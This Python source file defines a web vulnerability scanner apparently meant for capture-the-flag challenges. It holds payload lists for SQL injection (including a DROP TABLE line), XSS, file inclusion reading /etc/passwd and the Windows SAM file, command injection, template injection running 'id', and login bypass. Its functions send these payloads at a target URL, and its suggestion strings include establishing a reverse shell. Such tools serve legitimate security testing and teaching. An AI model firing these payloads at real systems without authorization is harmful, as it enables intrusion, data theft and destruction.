"""
Web Security Analyzer
Tests for common web vulnerabilities in CTF challenges.
"""

import asyncio
import re
from typing import Dict, List, Any, Optional
from urllib.parse import urljoin, urlparse, quote
import aiohttp

from .base import BaseAnalyzer, AnalysisResult, Finding, Severity


class WebAnalyzer(BaseAnalyzer):
    """
    Analyzes web applications for CTF-relevant vulnerabilities.
    """

    name = "web"
    description = "Web security analysis for CTF challenges"
    categories = ["web", "sqli", "xss", "lfi", "rce", "ssrf", "auth"]

    # Common SQLi payloads
    SQLI_PAYLOADS = [
        "' OR '1'='1",
        "' OR '1'='1'--",
        "' OR '1'='1'/*",
        "1' OR '1'='1",
        "admin'--",
        "' UNION SELECT NULL--",
        "' UNION SELECT 1,2,3--",
        "1; DROP TABLE users--",
        "' AND 1=1--",
        "' AND 1=2--",
    ]

    # XSS payloads
    XSS_PAYLOADS = [
        "<script>alert('XSS')</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "javascript:alert('XSS')",
        "'><script>alert('XSS')</script>",
        "\"><script>alert('XSS')</script>",
        "<body onload=alert('XSS')>",
    ]

    # LFI payloads
    LFI_PAYLOADS = [
        "../../../etc/passwd",
        "....//....//....//etc/passwd",
        "/etc/passwd",
        "..\\..\\..\\windows\\system32\\config\\sam",
        "/proc/self/environ",
        "php://filter/convert.base64-encode/resource=index.php",
        "php://input",
        "file:///etc/passwd",
    ]

    # Command injection payloads
    CMD_INJECTION_PAYLOADS = [
        "; ls -la",
        "| ls -la",
        "& ls -la",
        "`ls -la`",
        "$(ls -la)",
        "; cat /etc/passwd",
        "| cat /flag.txt",
        "; id",
        "|| id",
    ]

    # SSTI payloads
    SSTI_PAYLOADS = [
        "{{7*7}}",
        "${7*7}",
        "<%= 7*7 %>",
        "#{7*7}",
        "{{config}}",
        "{{self.__class__.__mro__}}",
        "${T(java.lang.Runtime).getRuntime().exec('id')}",
    ]

    def get_tests(self) -> List[Dict[str, Any]]:
        """Return list of available web security tests"""
        return [
            {
                "name": "sqli",
                "description": "SQL Injection testing",
                "function": self._test_sqli,
            },
            {
                "name": "xss",
                "description": "Cross-Site Scripting testing",
                "function": self._test_xss,
            },
            {
                "name": "lfi",
                "description": "Local File Inclusion testing",
                "function": self._test_lfi,
            },
            {
                "name": "cmd_injection",
                "description": "Command Injection testing",
                "function": self._test_cmd_injection,
            },
            {
                "name": "ssti",
                "description": "Server-Side Template Injection testing",
                "function": self._test_ssti,
            },
            {
                "name": "auth_bypass",
                "description": "Authentication bypass testing",
                "function": self._test_auth_bypass,
            },
            {
                "name": "headers",
                "description": "Security headers analysis",
                "function": self._test_headers,
            },
            {
                "name": "robots",
                "description": "Robots.txt and sitemap analysis",
                "function": self._test_robots,
            },
            {
                "name": "full",
                "description": "Run all web security tests",
                "function": self.analyze,
            },
        ]

    async def analyze(self, target: str, data: Dict[str, Any] = None) -> AnalysisResult:
        """Run comprehensive web analysis"""
        result = AnalysisResult(
            analyzer_name=self.name,
            target=target,
            success=True
        )

        # Normalize URL
        if not target.startswith(("http://", "https://")):
            target = f"http://{target}"

        data = data or {}

        # Run all tests
        test_funcs = [
            self._test_headers,
            self._test_robots,
            self._test_sqli,
            self._test_xss,
            self._test_lfi,
            self._test_cmd_injection,
            self._test_ssti,
            self._test_auth_bypass,
        ]

        for test_func in test_funcs:
            try:
                test_result = await test_func(target, **data)
                result.findings.extend(test_result.findings)
                result.suggestions.extend(test_result.suggestions)
            except Exception as e:
                self.logger.warning(f"Test {test_func.__name__} failed: {e}")

        # Add AI-generated suggestions if findings exist
        if result.findings:
            ai_suggestions = await self._get_ai_suggestions(target, result.findings)
            result.suggestions.extend(ai_suggestions)

        return result

    async def _test_sqli(self, target: str, **kwargs) -> AnalysisResult:
        """Test for SQL Injection vulnerabilities"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        forms = kwargs.get("forms", [])
        params = kwargs.get("params", {})

        async with aiohttp.ClientSession() as session:
            # Test URL parameters
            parsed = urlparse(target)
            if parsed.query:
                for payload in self.SQLI_PAYLOADS[:5]:
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{parsed.query}{quote(payload)}"
                    finding = await self._test_payload(session, test_url, payload, "SQLi")
                    if finding:
                        result.findings.append(finding)
                        break

            # Test form inputs
            for form in forms:
                for input_field in form.get("inputs", []):
                    if input_field.get("name"):
                        for payload in self.SQLI_PAYLOADS[:5]:
                            finding = await self._test_form_payload(
                                session, target, form, input_field["name"], payload, "SQLi"
                            )
                            if finding:
                                result.findings.append(finding)
                                break

        if result.findings:
            result.suggestions.append("Use sqlmap for automated SQL injection exploitation")
            result.suggestions.append("Try UNION-based injection to extract data")

        return result

    async def _test_xss(self, target: str, **kwargs) -> AnalysisResult:
        """Test for XSS vulnerabilities"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        async with aiohttp.ClientSession() as session:
            for payload in self.XSS_PAYLOADS[:5]:
                # Test in URL
                test_url = f"{target}?test={quote(payload)}"
                try:
                    async with session.get(test_url, timeout=10, ssl=False) as response:
                        content = await response.text()
                        if payload in content or payload.replace("'", "&#39;") not in content:
                            # Check if payload is reflected without encoding
                            if payload in content:
                                result.findings.append(self._create_finding(
                                    title="Reflected XSS Vulnerability",
                                    description=f"XSS payload reflected in response",
                                    severity=Severity.HIGH,
                                    evidence=f"Payload: {payload}",
                                    recommendation="Implement proper output encoding",
                                    tools=["Burp Suite", "XSS Hunter"]
                                ))
                                break
                except:
                    pass

        return result

    async def _test_lfi(self, target: str, **kwargs) -> AnalysisResult:
        """Test for Local File Inclusion"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        # Common LFI parameters
        lfi_params = ["file", "page", "include", "path", "doc", "document", "folder", "root", "pg"]

        async with aiohttp.ClientSession() as session:
            for param in lfi_params:
                for payload in self.LFI_PAYLOADS[:5]:
                    test_url = f"{target}?{param}={quote(payload)}"
                    try:
                        async with session.get(test_url, timeout=10, ssl=False) as response:
                            content = await response.text()
                            # Check for LFI indicators
                            lfi_indicators = ["root:", "/bin/bash", "daemon:", "[boot loader]", "<?php"]
                            for indicator in lfi_indicators:
                                if indicator in content:
                                    result.findings.append(self._create_finding(
                                        title="Local File Inclusion Vulnerability",
                                        description=f"LFI via parameter '{param}'",
                                        severity=Severity.CRITICAL,
                                        evidence=f"Payload: {payload}, Found: {indicator}",
                                        recommendation="Implement proper path validation",
                                        tools=["Burp Suite", "LFISuite"]
                                    ))
                                    result.suggestions.append(f"Try reading /flag.txt or /home/*/flag")
                                    result.suggestions.append("Use php://filter for source code disclosure")
                                    return result
                    except:
                        pass

        return result

    async def _test_cmd_injection(self, target: str, **kwargs) -> AnalysisResult:
        """Test for Command Injection"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        cmd_params = ["cmd", "exec", "command", "execute", "ping", "query", "ip", "host"]

        async with aiohttp.ClientSession() as session:
            for param in cmd_params:
                for payload in self.CMD_INJECTION_PAYLOADS[:5]:
                    test_url = f"{target}?{param}={quote(payload)}"
                    try:
                        async with session.get(test_url, timeout=10, ssl=False) as response:
                            content = await response.text()
                            # Check for command output indicators
                            cmd_indicators = ["uid=", "gid=", "root:", "total ", "drwx", "-rw-"]
                            for indicator in cmd_indicators:
                                if indicator in content:
                                    result.findings.append(self._create_finding(
                                        title="Command Injection Vulnerability",
                                        description=f"OS command injection via '{param}'",
                                        severity=Severity.CRITICAL,
                                        evidence=f"Payload: {payload}",
                                        recommendation="Use parameterized commands, avoid shell execution",
                                        tools=["Commix", "Burp Suite"]
                                    ))
                                    result.suggestions.append("Try: cat /flag.txt or /home/*/flag")
                                    result.suggestions.append("Establish reverse shell if possible")
                                    return result
                    except:
                        pass

        return result

    async def _test_ssti(self, target: str, **kwargs) -> AnalysisResult:
        """Test for Server-Side Template Injection"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        async with aiohttp.ClientSession() as session:
            for payload in self.SSTI_PAYLOADS[:5]:
                test_url = f"{target}?name={quote(payload)}"
                try:
                    async with session.get(test_url, timeout=10, ssl=False) as response:
                        content = await response.text()
                        # Check if template was evaluated
                        if "49" in content and "{{7*7}}" in payload:
                            result.findings.append(self._create_finding(
                                title="Server-Side Template Injection",
                                description="SSTI vulnerability detected",
                                severity=Severity.CRITICAL,
                                evidence=f"Payload: {payload} evaluated to 49",
                                recommendation="Sanitize template input",
                                tools=["tplmap", "SSTImap"]
                            ))
                            result.suggestions.append("Identify template engine (Jinja2, Twig, etc.)")
                            result.suggestions.append("Use tplmap for automated exploitation")
                            return result
                except:
                    pass

        return result

    async def _test_auth_bypass(self, target: str, **kwargs) -> AnalysisResult:
        """Test for authentication bypass"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        # Common admin paths
        admin_paths = ["/admin", "/admin.php", "/administrator", "/login", "/dashboard", "/panel"]

        # Auth bypass payloads
        auth_payloads = [
            {"username": "admin'--", "password": "anything"},
            {"username": "admin' OR '1'='1'--", "password": "anything"},
            {"username": "admin", "password": "' OR '1'='1"},
            {"username": "admin", "password": "admin"},
            {"username": "admin", "password": "password"},
            {"username": "admin", "password": "123456"},
        ]

        async with aiohttp.ClientSession() as session:
            for path in admin_paths:
                url = urljoin(target, path)
                try:
                    # Check if login page exists
                    async with session.get(url, timeout=10, ssl=False) as response:
                        if response.status == 200:
                            content = await response.text()
                            if any(x in content.lower() for x in ["login", "password", "username", "sign in"]):
                                result.suggestions.append(f"Login page found at {url}")

                                # Try auth bypass
                                for payload in auth_payloads:
                                    try:
                                        async with session.post(url, data=payload, timeout=10, ssl=False) as post_response:
                                            post_content = await post_response.text()
                                            # Check for successful login indicators
                                            if any(x in post_content.lower() for x in ["dashboard", "welcome", "logout", "admin panel"]):
                                                result.findings.append(self._create_finding(
                                                    title="Authentication Bypass",
                                                    description=f"Login bypassed at {url}",
                                                    severity=Severity.CRITICAL,
                                                    evidence=f"Credentials: {payload}",
                                                    recommendation="Fix SQL injection in login",
                                                    tools=["Burp Suite", "sqlmap"]
                                                ))
                                                return result
                                    except:
                                        pass
                except:
                    pass

        return result

    async def _test_headers(self, target: str, **kwargs) -> AnalysisResult:
        """Analyze security headers"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        async with aiohttp.ClientSession() as session:
            try:
                async with session.get(target, timeout=10, ssl=False) as response:
                    headers = dict(response.headers)

                    # Check for interesting headers
                    interesting = ["X-Powered-By", "Server", "X-Debug", "X-Flag", "X-Custom-Header"]
                    for header in interesting:
                        if header in headers:
                            result.findings.append(self._create_finding(
                                title=f"Information Disclosure: {header}",
                                description=f"Header reveals: {headers[header]}",
                                severity=Severity.LOW if header in ["Server", "X-Powered-By"] else Severity.MEDIUM,
                                evidence=f"{header}: {headers[header]}",
                            ))

                    # Check for missing security headers
                    security_headers = [
                        "X-Frame-Options",
                        "X-Content-Type-Options",
                        "Content-Security-Policy",
                        "Strict-Transport-Security"
                    ]
                    missing = [h for h in security_headers if h not in headers]
                    if missing:
                        result.suggestions.append(f"Missing security headers: {', '.join(missing)}")

            except Exception as e:
                result.error = str(e)

        return result

    async def _test_robots(self, target: str, **kwargs) -> AnalysisResult:
        """Check robots.txt and sitemap for hidden content"""
        result = AnalysisResult(analyzer_name=self.name, target=target, success=True)

        files_to_check = ["robots.txt", "sitemap.xml", ".well-known/security.txt"]

        async with aiohttp.ClientSession() as session:
            for file in files_to_check:
                url = urljoin(target, file)
                try:
                    async with session.get(url, timeout=10, ssl=False) as response:
                        if response.status == 200:
                            content = await response.text()
                            if content.strip():
                                result.findings.append(self._create_finding(
                                    title=f"Found {file}",
                                    description=f"File exists and contains content",
                                    severity=Severity.INFO,
                                    evidence=content[:500],
                                ))

                                # Extract disallowed paths from robots.txt
                                if file == "robots.txt":
                                    disallowed = re.findall(r"Disallow:\s*(.+)", content)
                                    for path in disallowed:
                                        path = path.strip()
                                        if path and path != "/":
                                            result.suggestions.append(f"Check hidden path: {path}")
                except:
                    pass

        return result

    async def _test_payload(
        self,
        session: aiohttp.ClientSession,
        url: str,
        payload: str,
        vuln_type: str
    ) -> Optional[Finding]:
        """Test a single payload against a URL"""
        try:
            async with session.get(url, timeout=10, ssl=False) as response:
                content = await response.text()
                # Look for error messages that indicate vulnerability
                error_indicators = [
                    "sql syntax", "mysql", "sqlite", "postgresql",
                    "ora-", "microsoft sql", "odbc", "syntax error"
                ]
                for indicator in error_indicators:
                    if indicator.lower() in content.lower():
                        return self._create_finding(
                            title=f"{vuln_type} Vulnerability Detected",
                            description=f"Error-based {vuln_type} found",
                            severity=Severity.HIGH,
                            evidence=f"Payload: {payload}, Indicator: {indicator}",
                            tools=["sqlmap", "Burp Suite"]
                        )
        except:
            pass
        return None

    async def _test_form_payload(
        self,
        session: aiohttp.ClientSession,
        target: str,
        form: Dict,
        param: str,
        payload: str,
        vuln_type: str
    ) -> Optional[Finding]:
        """Test a payload against a form parameter"""
        action = form.get("action", "")
        url = urljoin(target, action) if action else target
        method = form.get("method", "GET").upper()

        data = {param: payload}

        try:
            if method == "POST":
                async with session.post(url, data=data, timeout=10, ssl=False) as response:
                    content = await response.text()
            else:
                async with session.get(url, params=data, timeout=10, ssl=False) as response:
                    content = await response.text()

            error_indicators = ["sql syntax", "mysql", "sqlite", "syntax error"]
            for indicator in error_indicators:
                if indicator.lower() in content.lower():
                    return self._create_finding(
                        title=f"{vuln_type} in Form",
                        description=f"Vulnerability in parameter '{param}'",
                        severity=Severity.HIGH,
                        evidence=f"Form: {url}, Param: {param}, Payload: {payload}",
                    )
        except:
            pass
        return None

    async def _get_ai_suggestions(self, target: str, findings: List[Finding]) -> List[str]:
        """Get AI-powered suggestions based on findings"""
        if not findings:
            return []

        findings_summary = "\n".join([f"- {f.title}: {f.description}" for f in findings])
        prompt = f"""
Based on these web security findings for {target}:
{findings_summary}

Provide 3-5 specific, actionable next steps to exploit these vulnerabilities in a CTF context.
Focus on practical exploitation techniques and flag retrieval.
Be concise - one line per suggestion.
"""
        try:
            response = await self.ai.query(prompt)
            if response.success:
                # Parse suggestions from response
                lines = response.content.strip().split("\n")
                return [line.strip("- •1234567890.") .strip() for line in lines if line.strip()][:5]
        except:
            pass

        return []
